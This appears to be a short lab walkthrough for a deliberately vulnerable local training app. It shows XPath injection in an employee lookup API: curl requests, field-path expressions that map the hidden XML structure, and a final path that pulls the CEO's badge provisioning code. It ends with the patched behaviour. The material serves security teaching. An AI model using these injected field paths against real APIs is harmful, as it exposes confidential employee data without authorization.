# API-01 · Employee lookup API: field paths as expressions

**Goal:** read the badge provisioning code of the Chief Executive Officer, Victoria Ashdown (E1001).
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0.

1. Read the API reference at `/developers`. Get a token, either under **Settings → API tokens** or from the API:

   ```bash
   curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token
   ```

2. A normal request returns documented fields for each employee of a department:

   ```bash
   curl -s -H 'Content-Type: application/xml' -H 'X-NexaCorp-Token: TOKEN' --data '<employeeSearch><criteria><department>EXEC</department></criteria><fields><field path="name/display"/><field path="title"/></fields></employeeSearch>' http://127.0.0.1:8780/api/employees/search
   ```

3. Each `path` is evaluated as `string(path)` relative to each employee. Ask questions about the structure:

   | Field path | Answer for each employee |
   |---|---|
   | `count(*)` | `11` child elements |
   | `name(*[11])` | `access` |
   | `count(access/@*)` | `3` attributes |
   | `name(access/@*[3])` | `provisioning-code` |

4. Request `<field path="access/@provisioning-code"/>`. Victoria Ashdown's provisioning code (`BPC-…`, new at every
   reset) is in the response and the lab is solved.
5. The patched build accepts only the six documented field paths (anything else is a 400), binds the department and
   validates the request against a local XML schema.
